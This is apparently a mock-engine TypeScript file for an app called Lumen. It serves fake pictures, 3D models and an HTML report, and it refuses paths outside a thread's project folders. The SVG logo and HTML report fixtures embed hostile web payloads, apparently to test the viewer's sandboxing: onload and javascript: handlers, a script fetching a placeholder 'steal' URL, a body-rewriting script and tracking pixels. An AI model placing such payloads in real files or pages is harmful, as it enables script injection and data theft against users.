// PROTOCOL-2.md, "A file a reply points to", as the MockEngine answers it (round 9, lane reply): a few made-up files
// in every thread's folder, the pictures drawn here on a canvas (nothing is read from a disk), and the engine's own
// refusals in its own words for a path outside the thread's folders, a file that is not a picture and one too big.
import { EngineError } from '../../protocol/types';
import echo from '../../../../tools/mark/echo.svg?raw';
import { gearObj, gearsGlb, shot } from './models';
import { planetObj, universe } from './planet';

type M = { opts: { features: string[] } };
const ROOT = '/home/dev/lumen';

const LOGO_SVG = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="360" height="200" viewBox="0 0 360 200" onload="alert(1)">
  <style>.t { fill: #1c1c1b; font-family: sans-serif; font-size: 22px; font-weight: 700 } .s { fill: #595956; font-size: 13px; font-family: sans-serif }</style>
  <defs>
    <linearGradient id="g" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#0f6b5f"/><stop offset="1" stop-color="#2459b8"/></linearGradient>
    <filter id="blur"><feGaussianBlur stdDeviation="4"/></filter>
  </defs>
  <script>fetch('https://example.invalid/steal')</script>
  <rect width="360" height="200" fill="#ffffff"/>
  <rect x="24" y="24" width="72" height="72" rx="16" fill="url(#g)"/>
  <g transform="translate(24 24) scale(0.0703125)">${echo.slice(echo.indexOf('<path'), echo.indexOf('</svg>'))}</g>
  <text x="116" y="58" class="t">Lumen Next</text>
  <text x="116" y="80" class="s">Agents side by side</text>
  <circle cx="300" cy="150" r="30" fill="#eb6834" filter="url(#blur)"/>
  <image href="https://example.invalid/tracker.png" x="0" y="0" width="10" height="10"/>
  <foreignObject x="0" y="120" width="200" height="60"><div xmlns="http://www.w3.org/1999/xhtml">html</div></foreignObject>
  <a xlink:href="javascript:alert(2)"><rect x="24" y="120" width="160" height="40" rx="8" fill="#e4f6ea"/></a>
  <rect x="24" y="120" width="160" height="40" rx="8" fill="#e4f6ea" stroke="#247b50"/>
  <text x="44" y="146" class="s" style="fill:#247b50;font-weight:600">Ready for review</text>
</svg>`;

const OBJ = `# A part the agent made: a bracket
v 0 0 0
v 4 0 0
v 4 1 0
v 1 1 0
v 1 3 0
v 0 3 0
v 0 0 2
v 4 0 2
v 4 1 2
v 1 1 2
v 1 3 2
v 0 3 2
f 1 2 3 4
f 1 4 5 6
f 7 10 9 8
f 7 12 11 10
f 1 7 8 2
f 2 8 9 3
f 3 9 10 4
f 4 10 11 5
f 5 11 12 6
f 6 12 7 1
`;

const REPORT = `<!doctype html><html><head><style>body{font:14px/1.5 sans-serif;margin:16px;color:#1c1c1b}h1{font-size:18px;margin:0 0 8px}.ok{color:#247b50;font-weight:600}td{padding:4px 10px;border-bottom:1px solid #ededeb}</style></head><body><h1>Coverage report</h1><p>All <span class="ok">412 tests</span> passed.</p><table><tr><td>parse.ts</td><td>96%</td></tr><tr><td>svg.ts</td><td>91%</td></tr></table><script>document.body.innerHTML='<h1>pwned</h1>';parent.__pwned=4</script><img src="https://example.invalid/pixel.gif"></body></html>`;

function drawn(name: string): Promise<string> {
  if (typeof document === 'undefined') return Promise.resolve('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==');
  const wide = name === 'out/wide.png';
  const c = document.createElement('canvas');
  c.width = wide ? 2400 : 640;
  c.height = wide ? 320 : 400;
  const g = c.getContext('2d')!;
  g.fillStyle = name === 'out/flow.png' ? '#f4f4f2' : '#ffffff';
  g.fillRect(0, 0, c.width, c.height);
  g.fillStyle = '#1c1c1b';
  g.font = '600 22px sans-serif';
  if (name === 'out/login.png') {
    g.fillStyle = '#f6f6f4';
    g.fillRect(0, 0, 640, 48);
    g.fillStyle = '#1c1c1b';
    g.fillText('Sign in', 250, 120);
    g.strokeStyle = '#d3d3cf';
    g.lineWidth = 1;
    for (const y of [150, 210]) {
      g.strokeRect(200, y, 240, 40);
    }
    g.fillStyle = '#686863';
    g.font = '14px sans-serif';
    g.fillText('Email', 212, 175);
    g.fillText('Password', 212, 235);
    g.fillStyle = '#0f6b5f';
    g.fillRect(200, 280, 240, 40);
    g.fillStyle = '#ffffff';
    g.font = '600 15px sans-serif';
    g.fillText('Continue', 290, 305);
  } else if (name === 'out/flow.png') {
    const hs = [120, 200, 160, 260, 220];
    hs.forEach((h, i) => {
      g.fillStyle = ['#2a78d6', '#eb6834', '#1baf7a', '#eda100', '#6250d6'][i];
      g.fillRect(80 + i * 100, 340 - h, 60, h);
    });
    g.fillStyle = '#1c1c1b';
    g.fillText('Requests per second', 40, 40);
  } else {
    for (let x = 0; x < c.width; x += 80) {
      g.fillStyle = x % 160 ? '#e4f6ea' : '#e8f0fd';
      g.fillRect(x, 0, 80, c.height);
    }
    g.fillStyle = '#1c1c1b';
    g.fillText('A very wide screenshot of the whole dashboard, left to right', 40, 60);
  }
  return new Promise((ok) =>
    c.toBlob(async (b) => {
      const u = new Uint8Array(await b!.arrayBuffer());
      let s = '';
      for (let i = 0; i < u.length; i += 0x8000) s += String.fromCharCode(...u.subarray(i, i + 0x8000));
      ok(btoa(s));
    }, 'image/png'),
  );
}

const b64bytes = (u: Uint8Array) => {
  let s = '';
  for (let i = 0; i < u.length; i += 0x8000) s += String.fromCharCode(...u.subarray(i, i + 0x8000));
  return btoa(s);
};
/** Round 15, lane visuals: a made-up screenshot (models.ts) as a PNG's base64. */
const shotPng = (name: string) =>
  new Promise<string>((ok) => shot(name).toBlob(async (b) => ok(b64bytes(new Uint8Array(await b!.arrayBuffer()))), 'image/png'));
const SHOTS = ['mac-light', 'windows-dark', 'tablet-light', 'phone-light', 'phone-dark', 'phone-wrong-code'];

const made = new Map<string, Promise<string>>();
const b64text = (t: string) => btoa(unescape(encodeURIComponent(t)));
const FILES: Record<string, { mime: string; data: () => Promise<string> }> = {
  'out/login.png': { mime: 'image/png', data: () => drawn('out/login.png') },
  'out/flow.png': { mime: 'image/png', data: () => drawn('out/flow.png') },
  'out/wide.png': { mime: 'image/png', data: () => drawn('out/wide.png') },
  'out/logo.svg': { mime: 'image/svg+xml', data: async () => b64text(LOGO_SVG) },
  'models/bracket.obj': { mime: 'model/obj', data: async () => b64text(OBJ) },
  'out/report.html': { mime: 'text/html', data: async () => b64text(REPORT) },
  // Round 15, lane visuals: the gears (GLB, and OBJ with its materials), a gallery's screenshots, 40 more pictures.
  'models/gears.glb': { mime: 'model/gltf-binary', data: async () => b64bytes(gearsGlb()) },
  'models/gear.obj': { mime: 'model/obj', data: async () => b64text(gearObj().obj) },
  'models/gear.mtl': { mime: 'model/mtl', data: async () => b64text(gearObj().mtl) },
  ...Object.fromEntries(SHOTS.map((n) => [`out/shots/${n}.png`, { mime: 'image/png', data: () => shotPng(n) }])),
  // Round 17, lane visuals: what Sam's picture 29 named from her home folder (a PC's `C:~/…`), outside the project.
  '~/Documents/Certael/lumen-demo/planet.obj': { mime: 'model/obj', data: async () => b64text(planetObj()) },
  '~/Documents/Certael/lumen-universe.png': { mime: 'image/png', data: () => new Promise<string>((ok) => universe().toBlob(async (b) => ok(b64bytes(new Uint8Array(await b!.arrayBuffer()))), 'image/png')) },
  ...Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`out/many/shot-${i + 1}.png`, { mime: 'image/png', data: () => shotPng(i % 2 ? 'mac-dark' : 'phone-light') }])),
};

/** The thread's folder's own path for `written`, or why not, as the engine says it. */
function where(written: string): string {
  let p = written.trim().replace(/^file:\/\//, '');
  // Round 17: from the home folder, as `~/…` or a PC's `C:~/…` (reply_files.rs `written_path_from`); a file there is
  // shown when the thread named it (the stand-in's named files are the `~/` ones above).
  p = p.replace(/^[a-z]:(?=~[\\/])/i, '').replace(/^~\\/, '~/');
  if (p.startsWith('~/') && FILES[p.replace(/\\/g, '/')]) return p.replace(/\\/g, '/');
  if (!p || p.startsWith('~') || /^[a-z]+:/i.test(p)) throw new EngineError('bad-request', "Lumen shows a reply's pictures only from inside the thread's project and its own folders.");
  if (p.startsWith(ROOT + '/')) p = p.slice(ROOT.length + 1);
  else if (p.startsWith('/')) throw new EngineError('bad-request', "Lumen shows a reply's pictures only from inside the thread's project and its own folders.");
  const parts: string[] = [];
  for (const seg of p.split('/')) {
    if (!seg || seg === '.') continue;
    if (seg === '..') {
      if (!parts.length) throw new EngineError('bad-request', "Lumen shows a reply's pictures only from inside the thread's project and its own folders.");
      parts.pop();
    } else parts.push(seg);
  }
  return parts.join('/');
}

export async function file(m: M, p: Record<string, unknown>) {
  void m;
  const rel = where(String(p.path));
  if (rel === 'notes.png' || rel === '.env.png') throw new EngineError('bad-request', 'That file is not a picture or a model Lumen shows.');
  if (rel === 'out/huge.png' || rel === 'models/huge.glb') throw new EngineError('bad-request', 'Lumen shows a picture of at most 20 MB.');
  const f = FILES[rel];
  if (!f) throw new EngineError('not-found', 'There is no such file.');
  let d = made.get(rel);
  if (!d) made.set(rel, (d = f.data()));
  const bin = atob(await d);
  const from = Math.min(bin.length, p.from as number);
  const piece = bin.slice(from, from + Math.min(p.limit as number, 256 * 1024));
  return { data: piece ? btoa(piece) : '', total: bin.length, mime: f.mime, name: rel.split('/').pop()!, path: rel.startsWith('~/') ? `/home/dev/${rel.slice(2)}` : `${ROOT}/${rel}` };
}
